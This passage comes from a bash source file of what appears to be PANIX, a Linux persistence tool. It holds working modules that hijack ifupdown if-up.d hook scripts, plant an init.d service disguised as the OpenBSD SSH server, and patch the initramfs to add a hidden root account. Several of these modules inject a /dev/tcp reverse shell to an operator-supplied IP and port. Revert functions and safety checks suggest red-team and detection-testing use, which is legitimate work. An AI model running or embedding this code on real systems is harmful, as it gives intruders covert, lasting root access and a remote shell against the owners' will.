		local fallback_so="${lib_dir}/libpanix_hwcaps.so"
		if [[ -f "$fallback_so" ]]; then
			rm -f "$fallback_so"
			echo "[+] Removed payload library (fallback): $fallback_so"
			found=1
		fi
	done

	# Fallback: check common dynamic linker paths for stale SUID
	for ld_candidate in /lib64/ld-linux-x86-64.so.2 /lib/x86_64-linux-gnu/ld-linux-x86-64.so.2 /lib/ld-linux-x86-64.so.2; do
		local ld_resolved
		ld_resolved=$(readlink -f "$ld_candidate" 2>/dev/null)
		if [[ -n "$ld_resolved" && -f "$ld_resolved" && -u "$ld_resolved" ]]; then
			chmod u-s "$ld_resolved"
			echo "[+] Removed SUID bit (fallback): $ld_resolved"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX glibc-hwcaps persistence artifacts found."
	else
		echo "[*] Rebuilding dynamic linker cache..."
		ldconfig 2>/dev/null
		echo "[+] glibc-hwcaps persistence reverted."
	fi

	return 0
}

# Module: setup_ifupdown.sh
setup_ifupdown() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# ifupdown if-up.d persistence.
	#
	# Abuses /etc/network/if-up.d/ hook scripts to execute a payload
	# whenever a network interface is brought up via ifup (ifupdown).
	#
	# On Debian/Ubuntu systems using ifupdown for networking, any
	# executable script in /etc/network/if-up.d/ is run by run-parts
	# when an interface comes up. This module either injects a payload
	# into an existing if-up.d script (stealthier) or creates a new
	# plausible-looking script if none exist.
	#
	# The module verifies that ifupdown is actually managing at least
	# one interface before deploying — if networking is handled by
	# NetworkManager or systemd-networkd exclusively, this technique
	# won't trigger.
	#
	# Root only: /etc/network/if-up.d/ is owned by root.
	#
	# Triggers:
	#   - System boot (interfaces configured in /etc/network/interfaces)
	#   - Manual: sudo ifup <iface> / sudo ifdown <iface> && sudo ifup <iface>
	#   - DHCP renewal on ifupdown-managed interfaces
	#   - NetworkManager also calls run-parts /etc/network/if-up.d on
	#     interface up (via 01-ifupdown dispatcher), so it triggers on
	#     NM-managed systems too if the dispatcher is present.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_ifupdown() {
		echo "Usage: ./panix.sh --ifupdown [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --ifupdown --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --ifupdown --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_ifupdown
				exit 0
				;;
			* )
				echo "Invalid option for --ifupdown: $1"
				echo "Try './panix.sh --ifupdown --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "/etc/network/if-up.d/ is owned by root."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --ifupdown --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --ifupdown --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --ifupdown --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --ifupdown --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify /etc/network/if-up.d/ exists
	# ================================================================

	local ifupd_dir="/etc/network/if-up.d"

	if [[ ! -d "$ifupd_dir" ]]; then
		echo "[-] Error: $ifupd_dir does not exist."
		echo "    ifupdown does not appear to be installed on this system."
		echo "    Install with: apt install ifupdown (Debian/Ubuntu)"
		exit 1
	fi

	# ================================================================
	# Step 2: Detect available trigger mechanisms
	# ================================================================
	# /etc/network/if-up.d/ scripts can be triggered by several subsystems.
	# We detect which ones are present and inform the user.

	local triggers_found=0
	local trigger_summary=""

	# Check A: ifup command exists (classic ifupdown)
	if command -v ifup &>/dev/null; then
		triggers_found=$((triggers_found + 1))
		trigger_summary="${trigger_summary}\n    - ifup/ifdown (ifupdown package installed)"
		echo "[*] ifup command found (ifupdown is installed)"

		# Sub-check: are there non-lo interfaces configured?
		if [[ -f /etc/network/interfaces ]]; then
			if grep -E '^\s*iface\s+' /etc/network/interfaces 2>/dev/null | grep -qv '^\s*iface\s\+lo\s' || \
			   grep -E '^\s*auto\s+' /etc/network/interfaces 2>/dev/null | grep -qv '^\s*auto\s\+lo$' || \
			   grep -qE '^\s*allow-hotplug\s+' /etc/network/interfaces 2>/dev/null; then
				echo "[*] Non-loopback interfaces configured in /etc/network/interfaces"
			fi
		fi
	fi

	# Check B: NetworkManager 01-ifupdown dispatcher (NM -> if-up.d bridge)
	if [[ -x /etc/NetworkManager/dispatcher.d/01-ifupdown ]]; then
		triggers_found=$((triggers_found + 1))
		trigger_summary="${trigger_summary}\n    - NetworkManager (via 01-ifupdown dispatcher)"
		echo "[*] NetworkManager 01-ifupdown dispatcher present"
	fi

	# Check C: networkd-dispatcher (systemd-networkd -> can bridge to if-up.d)
	# If networkd-dispatcher is running, we can create a symlink from
	# routable.d/ to our script so systemd-networkd triggers it.
	local networkd_dispatcher=0
	if command -v networkd-dispatcher &>/dev/null || \
	   systemctl is-active networkd-dispatcher &>/dev/null 2>&1; then
		networkd_dispatcher=1
		triggers_found=$((triggers_found + 1))
		trigger_summary="${trigger_summary}\n    - networkd-dispatcher (via routable.d symlink)"
		echo "[*] networkd-dispatcher detected (systemd-networkd event handler)"
	fi

	if [[ $triggers_found -eq 0 ]]; then
		echo "[!] Warning: No known trigger mechanism detected for if-up.d scripts."
		echo "[!] The payload will be deployed but may not trigger automatically."
		echo "[!] Scripts will still run if 'run-parts /etc/network/if-up.d' is called manually."
		echo "[*] Proceeding with deployment..."
	fi

	# ================================================================
	# Step 3: Scan for existing scripts to hijack
	# ================================================================
	# Prefer injecting into an existing script for stealth.
	# Pick a script that:
	#   - Is a regular file and executable
	#   - Is not a symlink to a critical system tool
	#   - Is a shell script (starts with #!/bin/sh or #!/bin/bash)

	local target_script=""
	local hijacked=0

	for candidate in "$ifupd_dir"/*; do
		# Skip if not a regular file
		[[ -f "$candidate" ]] || continue
		# Skip the NM dispatcher bridge (modifying it could break NM<->ifupdown)
		[[ "$(basename "$candidate")" == "01-ifupdown" ]] && continue
		# Skip if it already has our marker
		grep -q "# PANIX" "$candidate" 2>/dev/null && continue
		# Prefer shell scripts
		if head -1 "$candidate" 2>/dev/null | grep -qE '^#!\s*/bin/(ba)?sh'; then
			target_script="$candidate"
			break
		fi
	done

	if [[ -n "$target_script" ]]; then
		echo "[*] Found existing if-up.d script to hijack: $target_script"

		# Backup the original
		cp "$target_script" "${target_script}.panix.bak"
		echo "[*] Backed up to: ${target_script}.panix.bak"

		# Inject payload near the top (after the shebang and any initial comments)
		# Find the first non-comment, non-empty line after the shebang
		local inject_line
		inject_line=$(awk '
			NR == 1 && /^#!/ { next }
			/^[[:space:]]*#/ { next }
			/^[[:space:]]*$/ { next }
			{ print NR; exit }
		' "$target_script")

		if [[ -z "$inject_line" ]]; then
			# Script is all comments/empty — append at the end
			inject_line=$(wc -l < "$target_script")
			((inject_line++))
		fi

		# Insert the payload before the first real command
		sed -i "${inject_line}i\\
\\n# Network interface initialization hook # PANIX\\n${payload} # PANIX" "$target_script"

		echo "[+] Injected payload into: $target_script"
		hijacked=1
	fi

	# ================================================================
	# Step 4: Create a new script if no existing one found
	# ================================================================

	if [[ $hijacked -eq 0 ]]; then
		echo "[*] No suitable existing script found — creating a new one."

		target_script="${ifupd_dir}/000resolvconf-up"
		# Avoid overwriting if it somehow exists
		if [[ -f "$target_script" ]]; then
			target_script="${ifupd_dir}/ethtool-config"
		fi
		if [[ -f "$target_script" ]]; then
			target_script="${ifupd_dir}/panix-netcfg"
		fi

		cat > "$target_script" << SCRIPT_EOF
#!/bin/sh
# Network interface post-up configuration hook
# Applies interface-specific tuning when brought up by ifupdown.

# Ensure we only run for real interfaces (not lo)
[ "\$IFACE" = "lo" ] && exit 0
[ "\$IFACE" = "--all" ] && exit 0
[ -z "\$IFACE" ] && exit 0

# Run post-up tasks
${payload} # PANIX

exit 0
SCRIPT_EOF

		chmod 0755 "$target_script"
		echo "[+] Created new if-up.d script: $target_script"
	fi

	# ================================================================
	# Step 5: Bridge networkd-dispatcher -> if-up.d (if applicable)
	# ================================================================
	# On systems using systemd-networkd + networkd-dispatcher (modern Ubuntu),
	# if-up.d scripts aren't triggered by default. We create a symlink from
	# networkd-dispatcher's routable.d/ to our script so it fires when an
	# interface reaches the "routable" state.

	local networkd_symlink=""
	if [[ $networkd_dispatcher -eq 1 ]]; then
		local routable_dir="/etc/networkd-dispatcher/routable.d"
		if [[ -d "$routable_dir" ]]; then
			local symlink_name
			symlink_name="${routable_dir}/$(basename "$target_script")"
			if [[ ! -e "$symlink_name" ]]; then
				ln -sf "$target_script" "$symlink_name"
				networkd_symlink="$symlink_name"
				echo "[+] Created networkd-dispatcher symlink: $symlink_name -> $target_script"
			else
				echo "[*] networkd-dispatcher symlink already exists: $symlink_name"
				networkd_symlink="$symlink_name"
			fi
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] ifupdown if-up.d persistence established!"
	echo "[*] Script:   $target_script"
	if [[ $hijacked -eq 1 ]]; then
		echo "[*] Method:   Injected into existing script (stealthier)"
		echo "[*] Backup:   ${target_script}.panix.bak"
	else
		echo "[*] Method:   Created new script"
	fi
	if [[ -n "$networkd_symlink" ]]; then
		echo "[*] Symlink:  $networkd_symlink (networkd-dispatcher bridge)"
	fi
	echo "[*] Payload fires whenever a network interface comes up."
	echo ""
	if [[ $triggers_found -gt 0 ]]; then
		echo "[*] Active trigger mechanisms on this system:"
		echo -e "$trigger_summary"
	else
		echo "[!] No automatic trigger mechanism detected."
		echo "[*] Manual trigger: sudo run-parts /etc/network/if-up.d"
	fi
	echo ""
	echo "[*] To trigger manually:"
	if command -v ifup &>/dev/null; then
		echo "    sudo ifdown <iface> && sudo ifup <iface>"
	fi
	if [[ $networkd_dispatcher -eq 1 ]]; then
		echo "    sudo networkctl reconfigure <iface>"
	fi
	echo "    sudo run-parts /etc/network/if-up.d"
	echo "    (or reboot)"
}

# Revert Module: revert_ifupdown.sh
revert_ifupdown() {
	usage_revert_ifupdown() {
		echo "Usage: ./panix.sh --revert ifupdown"
		echo "Reverts any changes made by the setup_ifupdown module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0
	local ifupd_dir="/etc/network/if-up.d"

	if [[ ! -d "$ifupd_dir" ]]; then
		echo "[-] $ifupd_dir does not exist. Nothing to revert."
		return 0
	fi

	# ================================================================
	# Step 1: Scan all scripts in if-up.d for PANIX artifacts
	# ================================================================

	for script in "$ifupd_dir"/*; do
		[[ -f "$script" ]] || continue

		if grep -q "# PANIX" "$script" 2>/dev/null; then
			local script_basename
			script_basename=$(basename "$script")

			# Check if a backup exists — this means we hijacked an existing script
			if [[ -f "${script}.panix.bak" ]]; then
				mv "${script}.panix.bak" "$script"
				echo "[+] Restored original script from backup: $script"
			else
				# No backup means we created this script — remove it entirely
				rm -f "$script"
				echo "[+] Removed PANIX-created script: $script"
			fi

			# Remove networkd-dispatcher symlink if it points to this script
			local routable_link="/etc/networkd-dispatcher/routable.d/${script_basename}"
			if [[ -L "$routable_link" ]]; then
				rm -f "$routable_link"
				echo "[+] Removed networkd-dispatcher symlink: $routable_link"
			fi

			found=1
		fi

		# Clean up orphaned backup files (edge case: marker was manually removed)
		if [[ -f "${script}.panix.bak" ]]; then
			rm -f "${script}.panix.bak"
			echo "[+] Removed orphaned backup: ${script}.panix.bak"
			found=1
		fi
	done

	# Also scan networkd-dispatcher routable.d for dangling symlinks to if-up.d
	local routable_dir="/etc/networkd-dispatcher/routable.d"
	if [[ -d "$routable_dir" ]]; then
		for link in "$routable_dir"/*; do
			if [[ -L "$link" ]]; then
				local link_target
				link_target=$(readlink -f "$link" 2>/dev/null)
				if [[ "$link_target" == "$ifupd_dir"/* ]] && [[ ! -e "$link_target" ]]; then
					rm -f "$link"
					echo "[+] Removed dangling networkd-dispatcher symlink: $link"
					found=1
				fi
			fi
		done
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX ifupdown persistence artifacts found."
	else
		echo "[+] ifupdown if-up.d persistence reverted."
	fi

	return 0
}

# Module: setup_initd_backdoor.sh
setup_initd_backdoor() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local command=""
	local initd_path="/etc/init.d/ssh-procps"

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_initd_backdoor() {
		echo "Usage: ./panix.sh --initd-backdoor [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default init.d settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom init.d settings"
		echo "  --command <command>          Specify custom command"
		echo "  --path <path>                Specify custom /etc/init.d/ file path"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				initd_path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --initd --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --initd --custom --command \"nohup setsid bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --path \"/etc/init.d/initd-backdoor\""
				exit 0
				;;
			--help|-h)
				usage_initd_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --initd: $1"
				echo "Try './panix.sh --initd --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --initd --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --initd --help' for more information."
		exit 1
	fi

	create_initd_script() {
		local payload=$1
		mkdir -p /etc/init.d
		cat <<-EOF > $initd_path
		#! /bin/sh
		### BEGIN INIT INFO
		# Provides:             ssh sshd
		# Required-Start:       \$remote_fs \$syslog \$network
		# Required-Stop:        \$remote_fs \$syslog
		# Default-Start:        2 3 4 5
		# Default-Stop:        
		# Short-Description:    OpenBSD Secure Shell server
		### END INIT INFO

		$payload
		EOF
		chmod +x $initd_path
	}

	establish_persistence() {
		if sudo which update-rc.d >/dev/null 2>&1; then
			sudo update-rc.d $(basename $initd_path) defaults
		elif sudo which chkconfig >/dev/null 2>&1; then
			sudo chkconfig --add $(basename $initd_path)
			sudo chkconfig $(basename $initd_path) on
		elif sudo which systemctl >/dev/null 2>&1; then
			# Create systemd service
			local service_name=$(basename $initd_path)
			local service_path="/etc/systemd/system/${service_name}.service"
			cat <<-EOF > $service_path
			[Unit]
			Description=Custom Init Script
			After=network.target

			[Service]
			Type=simple
			ExecStart=$initd_path start
			ExecStop=$initd_path stop
			ExecReload=$initd_path reload
			Restart=always
			RestartSec=5
			TimeoutStopSec=30
			TimeoutStartSec=30

			[Install]
			WantedBy=multi-user.target
			EOF
			sudo systemctl daemon-reload
			sudo systemctl enable $service_name
			sudo systemctl start $service_name &
		elif sudo which service >/dev/null 2>&1; then
			# Using service to start the script directly
			sudo service $(basename $initd_path) start
		else
			echo "Error: No suitable method found to establish persistence."
			exit 1
		fi
	}

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --initd --help' for more information."
			exit 1
		fi

		local payload="nohup setsid bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'"
		if [[ ! -f $initd_path ]]; then
			create_initd_script "$payload"
		else
			echo "$payload" >> $initd_path
		fi
		establish_persistence
		echo "[+] init.d backdoor established!"

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $initd_path ]]; then
			echo "Error: --command and --path must be specified when using --custom."
			echo "Try './panix.sh --initd --help' for more information."
			exit 1
		fi

		if [[ ! -f $initd_path ]]; then
			create_initd_script "$command"
		else
			echo "$command" >> $initd_path
		fi
		establish_persistence
		echo "[+] init.d backdoor established"
	fi
}

# Revert Module: revert_initd_backdoor.sh
revert_initd() {
	usage_revert_initd() {
		echo "Usage: ./panix.sh --revert initd"
		echo "Reverts any changes made by the setup_initd_backdoor module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local initd_path="/etc/init.d/ssh-procps"
	local service_name=$(basename "$initd_path")
	local service_path="/etc/systemd/system/${service_name}.service"

	# Stop the service if it's running
	if systemctl is-active --quiet "$service_name.service"; then
		echo "[+] Stopping '$service_name' service..."
		systemctl stop "$service_name.service"
	else
		echo "[-] '$service_name' service is not running."
	fi

	# Disable the service if it's enabled
	if systemctl is-enabled --quiet "$service_name.service"; then
		echo "[+] Disabling '$service_name' service..."
		systemctl disable "$service_name.service"
	else
		echo "[-] '$service_name' service is not enabled."
	fi

	# Remove the systemd service file
	if [[ -f "$service_path" ]]; then
		echo "[+] Removing systemd service file '$service_path'..."
		rm -f "$service_path"
	else
		echo "[-] Systemd service file '$service_path' not found."
	fi

	# Remove the init.d script
	if [[ -f "$initd_path" ]]; then
		echo "[+] Removing init.d script '$initd_path'..."
		rm -f "$initd_path"
	else
		echo "[-] Init.d script '$initd_path' not found."
	fi

	# Remove symlinks created by update-rc.d
	if command -v update-rc.d &> /dev/null; then
		echo "[+] Removing init.d symlinks using 'update-rc.d'..."
		update-rc.d -f "$service_name" remove
	fi

	# Remove symlinks created by chkconfig
	if command -v chkconfig &> /dev/null; then
		echo "[+] Removing init.d symlinks using 'chkconfig'..."
		chkconfig --del "$service_name"
	fi

	# Reload systemd daemon
	echo "[+] Reloading systemd daemon..."
	systemctl daemon-reload

	# Kill any processes started by the init.d script
	echo "[+] Killing any processes started by '$initd_path'..."
	pkill -f "$initd_path"

	return 0
}

# Module: setup_initramfs.sh
setup_initramfs() {
	# Ensure that only root can run this module.
	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_initramfs() {
		echo "Usage: ./panix.sh --initramfs [OPTIONS]"
		echo ""
		echo "Required options:"
		echo "  --username <name>         Specify the username to be added"
		echo "  --password <password>     Specify the plaintext password for the user"
		echo "  --snapshot yes            Confirm you have a snapshot/backup (for safety)"
		echo ""
		echo "Persistence method (choose exactly one):"
		echo "  --dracut                  Use dracut-based initramfs modification method (requires dracut-core)"
		echo "  --binwalk                 Use binwalk-based initramfs modification method (requires binwalk and initramfs-tools)"
	}

	# Initialize option flags.
	local use_dracut=0
	local use_binwalk=0
	local snapshot=""
	local username=""
	local password=""

	while [[ "$1" != "" ]]; do
		case $1 in
			--dracut)
				use_dracut=1
				;;
			--binwalk)
				use_binwalk=1
				;;
			--username)
				shift
				username="$1"
				;;
			--password)
				shift
				password="$1"
				;;
			--snapshot)
				shift
				snapshot="$1"
				;;
			--help|-h)
				usage_initramfs
				exit 0
				;;
			--examples)
				echo "Examples:"
				echo "sudo ./panix.sh --initramfs --dracut --username panix --password secret --snapshot yes"
				echo "sudo ./panix.sh --initramfs --binwalk --username panix --password secret --snapshot yes"
				exit 0
				;;
			*)
				echo "Invalid option: $1"
				usage_initramfs
				exit 1
				;;
		esac
		shift
	done

	# Ensure exactly one persistence method is chosen.
	if [[ $use_dracut -eq 0 && $use_binwalk -eq 0 ]]; then
		echo "Error: You must specify either --dracut or --binwalk."
		usage_initramfs
		exit 1
	fi
	if [[ $use_dracut -eq 1 && $use_binwalk -eq 1 ]]; then
		echo "Error: You cannot specify both --dracut and --binwalk."
		usage_initramfs
		exit 1
	fi

	# Verify that the required flags are provided.
	if [[ -z "$username" || -z "$password" ]]; then
		echo "Error: You must specify both --username and --password."
		usage_initramfs
		exit 1
	fi

	if [[ "$snapshot" != "yes" ]]; then
		echo "[!] Error: This module is potentially dangerous and can lock you out of your system."
		echo "[!] Learning how to undo the changes in the initramfs rescue shell is great a learning experience however!"
		echo "[!] For safety, you must supply --snapshot yes. Aborting."
		exit 1
	fi

	# Generate the password hash using openssl.
	local user_hash
	user_hash=$(openssl passwd -6 "$password")
	if [[ -z "$user_hash" ]]; then
		echo "Error: Failed to generate password hash."
		exit 1
	fi

	# Escape dollar signs so the hash is stored literally in the injected file.
	local escaped_hash
	escaped_hash=$(echo "$user_hash" | sed 's/\$/\\\$/g')

	#############################
	# Dracut-Based Method
	#############################
	if [[ $use_dracut -eq 1 ]]; then
		if ! command -v dracut &>/dev/null; then
			echo "Error: dracut-core is not installed. Please install it before continuing."
			exit 1
		fi

		if [ -f /etc/os-release ]; then
			. /etc/os-release
		fi
		if [[ "$ID" == "rhel" || "$ID" == "centos" || "$ID" == "fedora" ]]; then
			echo "[!] Warning: This might fail on Red Hat based systems due to differences in initramfs handling."
		fi

		echo "[!] Will inject user '${username}' with hashed password '${user_hash}' (password: '${password}') into the initramfs."

		echo "[!] Preparing Dracut-based initramfs persistence..."
		mkdir -p /usr/lib/dracut/modules.d/99panix || { echo "Error: Could not create /usr/lib/dracut/modules.d/99panix"; exit 1; }
		
		# Create a simple module setup script that uses a single hook.
		cat <<'EOF' > /usr/lib/dracut/modules.d/99panix/module-setup.sh
#!/bin/bash
check()  { return 0; }
depends() { return 0; }
install() {
	inst_hook pre-pivot 99 "$moddir/backdoor-user.sh"
}
EOF
		chmod +x /usr/lib/dracut/modules.d/99panix/module-setup.sh
		echo "[+] Created dracut module setup script at /usr/lib/dracut/modules.d/99panix/module-setup.sh"

		# Create the helper script named backdoor-user.sh.
		cat <<EOF > /usr/lib/dracut/modules.d/99panix/backdoor-user.sh
#!/bin/sh

# Remount the real root if it's read-only
mount -o remount,rw /sysroot 2>/dev/null || {
	echo "[dracut] Could not remount /sysroot as RW. Exiting."
	exit 1
}

# Function to check if a user already exists in a file
check_user_exists() {
	target="\$1"
	file="\$2"
	while read -r line; do
		if echo "\$line" | grep -q "^\$target:"; then
			return 0  # User exists
		fi
	done < "\$file"
	return 1  # User does not exist
}

# Check and add the user to /etc/shadow
if check_user_exists "${username}" /sysroot/etc/shadow; then
	echo "[dracut] User '${username}' already exists in /etc/shadow. Skipping."
else
	echo "${username}:${escaped_hash}:19000:0:99999:7:::" >> /sysroot/etc/shadow
	echo "[dracut] Added '${username}' to /etc/shadow."
fi

# Check and add the user to /etc/passwd
if check_user_exists "${username}" /sysroot/etc/passwd; then
	echo "[dracut] User '${username}' already exists in /etc/passwd. Skipping."
else
	echo "${username}:x:0:0::/root:/bin/bash" >> /sysroot/etc/passwd
	echo "[dracut] Added '${username}' to /etc/passwd."
fi

# Check and add the user to /etc/group
if check_user_exists "${username}" /sysroot/etc/group; then
	echo "[dracut] User '${username}' already exists in /etc/group. Skipping."
else
	echo "${username}:x:1337:" >> /sysroot/etc/group
	echo "[dracut] Added '${username}' to /etc/group."
fi
EOF
		chmod +x /usr/lib/dracut/modules.d/99panix/backdoor-user.sh
		echo "[+] Created dracut helper script at /usr/lib/dracut/modules.d/99panix/backdoor-user.sh"

		echo "[!] Rebuilding initramfs with dracut..."
		dracut --force /boot/initrd.img-$(uname -r) $(uname -r)
		if [[ $? -ne 0 ]]; then
			echo "Error: dracut failed to rebuild initramfs."
			exit 1
		fi
		echo "[+] Dracut rebuild complete."
	fi

	#############################
	# Binwalk-Based Method
	#############################

	# Source: https://breachlabs.io/initramfs-persistence-technique/

	if [[ $use_binwalk -eq 1 ]]; then
		if ! command -v binwalk &>/dev/null || ! command -v unmkinitramfs &>/dev/null; then
			echo "Error: binwalk and/or unmkinitramfs (from initramfs-tools) are not installed."
			exit 1
		fi

		echo "[!] Preparing Binwalk-based initramfs persistence..."
		TMP_DIR=$(mktemp -d /tmp/initramfs.XXXXXX) || { echo "Error: Could not create temporary directory"; exit 1; }
		echo "[!] Temporary directory: $TMP_DIR"

		local INITRD="/boot/initrd.img-$(uname -r)"
		cp "$INITRD" "${INITRD}.bak" || { echo "Error: Could not backup initrd.img"; exit 1; }
		echo "[+] Backup created: ${INITRD}.bak"

		cp "$INITRD" "$TMP_DIR/initrd.img" || { echo "Error: Could not copy initrd.img to temporary directory"; exit 1; }
		cd "$TMP_DIR" || exit 1

		# Use binwalk to determine the trailer address.
		ADDRESS=$(binwalk initrd.img | grep TRAILER | tail -1 | awk '{print $1}')
		if [[ -z "$ADDRESS" ]]; then
			echo "Error: Could not determine trailer address using binwalk."
			exit 1
		fi
		echo "[!] Trailer address: $ADDRESS"

		dd if=initrd.img of=initrd.img-begin count=$ADDRESS bs=1 2>/dev/null || { echo "Error: dd failed (begin)"; exit 1; }

		unmkinitramfs initrd.img initrd_extracted || { echo "Error: unmkinitramfs failed"; exit 1; }
		
		INIT_FILE="initrd_extracted/main/init"
		if [[ ! -f "$INIT_FILE" ]]; then
			echo "Error: Could not find initramfs main/init file."
			exit 1
		fi
		sed -i "/maybe_break init/i mount -o remount,rw \\\${rootmnt}\n\
# Use sed to remove lines starting with $username in /etc/passwd\n\
sed -i \"/^${username}:/d\" \\\${rootmnt}/etc/passwd\n\
# Use sed to remove lines starting with $username in /etc/shadow\n\
sed -i \"/^${username}:/d\" \\\${rootmnt}/etc/shadow\n\
# Use sed to remove lines starting with $username in /etc/group\n\
sed -i \"/^${username}:/d\" \\\${rootmnt}/etc/group\n\
echo \"${username}:x:0:0::/root:/bin/bash\" >> \\\${rootmnt}/etc/passwd\n\
echo '${username}:${user_hash}:19000:0:99999:7:::' >> \\\${rootmnt}/etc/shadow\n\
echo \"${username}:x:1337:\" >> \\\${rootmnt}/etc/group\n" "$INIT_FILE"

		mkdir -p initrd_repacked
		cd initrd_extracted/main || exit 1
		find . | sort | cpio -R 0:0 -o -H newc | gzip > ../../initrd.img-end || { echo "Error: Failed to repack initramfs"; exit 1; }
		cd "$TMP_DIR" || exit 1
		cat initrd.img-begin initrd.img-end > initrd.img-new || { echo "Error: Failed to combine initrd parts"; exit 1; }
		cp initrd.img-new "$INITRD" || { echo "Error: Could not install new initramfs"; exit 1; }
		echo "[+] Binwalk-based initramfs persistence applied. New initramfs installed."

		cd /
		rm -rf "$TMP_DIR"
	fi

	echo "[!] WARNING: Ensure you have a recent snapshot/backup of your system before proceeding."
}

# Revert Module: revert_initramfs.sh
# Function to revert initramfs changes
revert_initramfs() {
	usage_revert_initramfs() {
		echo "Usage: sudo ./panix.sh --revert initramfs"
		echo "This reverts changes made by the initramfs persistence module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# 1. Restore the original initramfs backup (if it exists)
	local initrd="/boot/initrd.img-$(uname -r)"
	local initrd_backup="${initrd}.bak"

	if [[ -f "$initrd_backup" ]]; then
		echo "[!] Restoring initramfs from backup: $initrd_backup..."
		cp "$initrd_backup" "$initrd"
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to restore initramfs from backup."
			return 1
		fi
		echo "[+] Initramfs restored successfully."
	else
		echo "[-] No backup initramfs found at $initrd_backup. Skipping restore."
	fi

	# 2. Remove the custom dracut module directory (if it exists)
	local dracut_dir="/usr/lib/dracut/modules.d/99panix"
	if [[ -d "$dracut_dir" ]]; then
		echo "[!] Removing custom dracut module directory: $dracut_dir..."
		rm -rf "$dracut_dir"
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to remove dracut module directory."
			return 1
		fi
		echo "[+] Custom dracut module directory removed."
	else
		echo "[-] Custom dracut module directory not found: $dracut_dir"
	fi

	# 3. Rebuild the initramfs using dracut or update-initramfs
	if command -v dracut &>/dev/null; then
		echo "[!] Rebuilding initramfs using dracut..."
		dracut --force "$initrd" "$(uname -r)"
		if [[ $? -ne 0 ]]; then
			echo "Error: dracut failed to rebuild initramfs."
			return 1
		fi
		echo "[+] Initramfs rebuilt successfully with dracut."
	elif command -v update-initramfs &>/dev/null; then
		echo "[!] Rebuilding initramfs using update-initramfs..."
		update-initramfs -u -k "$(uname -r)"
		if [[ $? -ne 0 ]]; then
			echo "Error: update-initramfs failed to rebuild initramfs."
			return 1
		fi
		echo "[+] Initramfs rebuilt successfully with update-initramfs."
	else
		echo "Warning: Neither dracut nor update-initramfs is installed. Skipping initramfs rebuild."
	fi

	# 4. Clean up temporary files (if applicable)
	local tmp_dir="/tmp/initramfs*"
	echo "[!] Cleaning up temporary files..."
	rm -rf $tmp_dir
	if [[ $? -ne 0 ]]; then
		echo "Error: Failed to clean up temporary files."
		return 1
	fi
	echo "[+] Temporary files cleaned up."

	echo "[+] Initramfs persistence reverted successfully."
	return 0
}

# Module: setup_inputrc.sh
setup_inputrc() {
	local default=0
	local custom=0
	local ip=""
	local port=""
